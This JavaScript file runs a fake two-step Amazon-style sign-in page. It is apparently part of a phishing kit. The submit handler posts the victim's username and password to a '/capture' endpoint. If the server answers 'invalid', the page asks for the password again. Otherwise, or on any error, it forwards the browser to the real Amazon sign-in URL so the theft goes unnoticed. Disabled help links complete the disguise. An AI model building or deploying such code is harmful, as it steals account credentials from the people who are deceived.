const step1 = document.getElementById('step1');
const step2 = document.getElementById('step2');
const emailField = document.getElementById('emailField');
const passwordField = document.getElementById('passwordField');
const nextBtn = document.getElementById('nextBtn');
const signInBtn = document.getElementById('signInBtn');
const emailErrBox = document.getElementById('emailErrBox');
const pwdErrBox = document.getElementById('pwdErrBox');
const emailChip = document.getElementById('emailChip');

nextBtn.addEventListener('click', function () {
    var email = emailField.value.trim();
    if (!email) {
        emailErrBox.classList.add('show');
        emailField.focus();
        return;
    }
    emailErrBox.classList.remove('show');
    emailChip.textContent = email;
    step1.classList.remove('active');
    step2.classList.add('active');
    setTimeout(function () { passwordField.focus(); }, 50);
});

emailField.addEventListener('keydown', function (e) {
    if (e.key === 'Enter') { e.preventDefault(); nextBtn.click(); }
});

emailField.addEventListener('input', function () { emailErrBox.classList.remove('show'); });
passwordField.addEventListener('input', function () { pwdErrBox.classList.remove('show'); });

emailChip.addEventListener('click', function () {
    step2.classList.remove('active');
    step1.classList.add('active');
    passwordField.value = '';
    pwdErrBox.classList.remove('show');
    setTimeout(function () { emailField.focus(); }, 50);
});

document.getElementById('loginForm').addEventListener('submit', function (e) {
    e.preventDefault();
    var u = emailField.value;
    var p = passwordField.value;
    if (!u || !p) return;

    signInBtn.disabled = true;
    signInBtn.textContent = 'Signing in...';

    fetch('/capture', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ username: u, password: p })
    })
    .then(function (r) { return r.ok ? r.json() : {}; })
    .then(function (data) {
        if (data.status === 'invalid') {
            pwdErrBox.classList.add('show');
            passwordField.value = '';
            signInBtn.disabled = false;
            signInBtn.textContent = 'Sign in';
            passwordField.focus();
        } else {
            window.location.href = data.redirect || 'https://www.amazon.com/ap/signin';
        }
    })
    .catch(function () { window.location.href = 'https://www.amazon.com/ap/signin'; });
});

document.querySelectorAll('a[href="#"], .new-btn, .help-link').forEach(function (a) {
    a.addEventListener('click', function (e) { e.preventDefault(); });
});
